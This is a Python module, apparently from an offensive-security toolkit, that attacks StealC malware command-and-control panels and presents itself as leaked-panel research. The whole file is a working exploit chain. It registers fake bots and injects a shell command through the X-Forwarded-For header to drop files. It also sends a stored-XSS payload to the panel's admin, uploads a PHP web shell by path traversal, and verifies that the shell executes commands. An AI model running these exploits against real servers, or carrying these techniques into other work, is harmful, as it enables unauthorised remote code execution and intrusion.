#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""StealC C2 panel bot-gateway and operator UI helpers (leaked-panel research)."""

from __future__ import annotations

import base64
import json
import re
import secrets
import uuid
from typing import Any, Optional
from urllib.parse import urlencode

from lib.protocols.http.zip_slip import ZipSlipArchive

_V1_MARKERS = ("stealc", "StealC", "/admin/main.php", "download_all")
_V2_MARKERS = ("stealc_v2", "stealc v2", "Grabber", "Markers", "Blocklist")
_GATEWAY_RE = re.compile(r"[\"/]([a-f0-9]{16}\.php)", re.I)


class StealcPanel(ZipSlipArchive):
    """Mixin for StealC v1/v2 C2 panels (bot API + admin UI fingerprints)."""

    V1_BOT_API_PATH = "/api.php"
    V1_DEFAULT_BUILD = "default"
    V2_DEFAULT_BUILD = "main1"
    V2_WORKER_DELAY_S = 130
    V2_METAMASK_PREFIX = (
        r"plugins\MetaMask\Chrome\Default\Local Extension Settings"
    )

    @classmethod
    def random_hwid(cls) -> str:
        return str(uuid.uuid4()).upper()

    @classmethod
    def detect_version(cls, body: str) -> Optional[str]:
        text = body or ""
        lower = text.lower()
        if "stealc_v2" in lower or "stealc v2" in lower:
            return "v2"
        if any(m.lower() in lower for m in ("stealc", "stealc panel")):
            return "v1"
        return None

    @classmethod
    def is_stealc_panel(cls, body: str) -> bool:
        text = body or ""
        if cls.detect_version(text):
            return True
        return any(m in text for m in _V1_MARKERS) or any(m in text for m in _V2_MARKERS)

    def discover_v2_gateway_path(self, pages: Optional[tuple[str, ...]] = None) -> Optional[str]:
        for path in pages or ("/", "/index.php", "/admin/", "/login.php"):
            resp = self.http_request("GET", path, allow_redirects=True)
            if not resp:
                continue
            match = _GATEWAY_RE.search(resp.text or "")
            if match:
                name = match.group(1)
                return name if name.startswith("/") else f"/{name}"
        return None

    def v1_bot_checkin(
        self,
        *,
        build: str = "",
        hwid: str = "",
        x_forwarded_for: str = "",
        extra_data: Optional[dict[str, str]] = None,
    ):
        payload = {"build": build or self.V1_DEFAULT_BUILD, "hwid": hwid or self.random_hwid()}
        if extra_data:
            payload.update(extra_data)
        headers = {}
        if x_forwarded_for:
            headers["X-Forwarded-For"] = x_forwarded_for
        return self.http_request(
            "POST",
            self.V1_BOT_API_PATH,
            data=urlencode(payload),
            headers=headers,
            allow_redirects=False,
        )

    @classmethod
    def v1_shell_drop_xff(cls, webroot_file: str, shell_b64: str) -> str:
        """X-Forwarded-For value that drops a file when passed through downloader exec()."""
        target = webroot_file.strip()
        inner = f"echo -n {shell_b64} | base64 -d > {target}"
        return f"m $({inner})m"

    @classmethod
    def v1_self_fire_xss_xff(cls, admin_main: str = "main.php", parse_offset: int = 25) -> str:
        action = (
            f"fetch('{admin_main}?action=download_all&page=1&parse_offset={int(parse_offset)}')"
        )
        return f'<img src=x onerror="{action}">'

    @staticmethod
    def tiny_php_shell_v1() -> bytes:
        return b"<?php echo 'KS-STEALC:'; echo shell_exec($_REQUEST['0']??'id'); ?>"

    @staticmethod
    def tiny_php_shell_v2() -> bytes:
        return b"<?php echo 'KS-STEALC:'; echo shell_exec($_GET['cmd']??'id'); ?>"

    def v1_trigger_download_all(
        self,
        session_id: str,
        *,
        admin_path: str = "/admin/main.php",
        page: int = 1,
        parse_offset: int = 25,
    ):
        cookies = {"PHPSESSID": session_id.strip()}
        query = urlencode(
            {
                "action": "download_all",
                "page": str(page),
                "parse_offset": str(parse_offset),
            }
        )
        path = admin_path if "?" not in admin_path else admin_path.split("?", 1)[0]
        return self.http_request(
            "GET",
            f"{path}?{query}",
            cookies=cookies,
            allow_redirects=False,
        )

    def v2_post_gateway(
        self,
        gateway_path: str,
        message: dict[str, Any],
        *,
        x_forwarded_for: str = "",
    ):
        body = base64.b64encode(
            json.dumps(message, separators=(",", ":")).encode()
        ).decode()
        headers = {"Content-Type": "application/octet-stream"}
        if x_forwarded_for:
            headers["X-Forwarded-For"] = x_forwarded_for
        return self.http_request(
            "POST",
            gateway_path,
            data=body,
            headers=headers,
            allow_redirects=False,
        )

    def v2_parse_gateway_json(self, resp) -> Optional[dict[str, Any]]:
        if not resp:
            return None
        text = (resp.text or "").strip()
        if not text:
            return None
        try:
            return json.loads(text)
        except json.JSONDecodeError:
            pass
        try:
            return json.loads(base64.b64decode(text, validate=False).decode(errors="replace"))
        except (ValueError, json.JSONDecodeError):
            return None

    def v2_create_bot(
        self,
        gateway_path: str,
        *,
        build: str = "",
        hwid: str = "",
        x_forwarded_for: str = "",
    ) -> tuple[Optional[str], Optional[dict[str, Any]]]:
        msg = {
            "type": "create",
            "build": build or self.V2_DEFAULT_BUILD,
            "hwid": hwid or self.random_hwid(),
        }
        resp = self.v2_post_gateway(gateway_path, msg, x_forwarded_for=x_forwarded_for)
        data = self.v2_parse_gateway_json(resp)
        if not data:
            return None, None
        token = str(data.get("access_token") or "").strip() or None
        return token, data

    @classmethod
    def v2_metamask_traversal_filename(cls, web_shell_name: str = "rce.php") -> str:
        name = web_shell_name.lstrip("/")
        return rf"{cls.V2_METAMASK_PREFIX}\..\..\html\{name}"

    def v2_upload_traversal_file(
        self,
        gateway_path: str,
        access_token: str,
        file_bytes: bytes,
        *,
        traversal_filename: str = "",
    ) -> Optional[dict[str, Any]]:
        fname = traversal_filename or self.v2_metamask_traversal_filename()
        msg = {
            "type": "upload_file",
            "access_token": access_token,
            "filename": base64.b64encode(fname.encode()).decode(),
            "data": base64.b64encode(file_bytes).decode(),
        }
        resp = self.v2_post_gateway(gateway_path, msg)
        return self.v2_parse_gateway_json(resp)

    def probe_v1_bot_api(self) -> bool:
        marker = f"ks-probe-{secrets.token_hex(4)}"
        resp = self.v1_bot_checkin(x_forwarded_for=marker)
        return bool(resp and int(resp.status_code or 0) in (200, 201, 204))

    def verify_webshell(
        self,
        shell_path: str,
        *,
        param: str = "cmd",
        value: str = "id",
        marker: str = "KS-STEALC:",
    ) -> tuple[bool, str]:
        if param == "0":
            path = f"{shell_path}?0={value}"
        else:
            path = f"{shell_path}?{param}={value}"
        resp = self.http_request("GET", path, allow_redirects=False)
        if not resp or int(resp.status_code or 0) != 200:
            return False, ""
        body = resp.text or ""
        if marker in body:
            return True, body.strip()[:2000]
        return False, body[:500]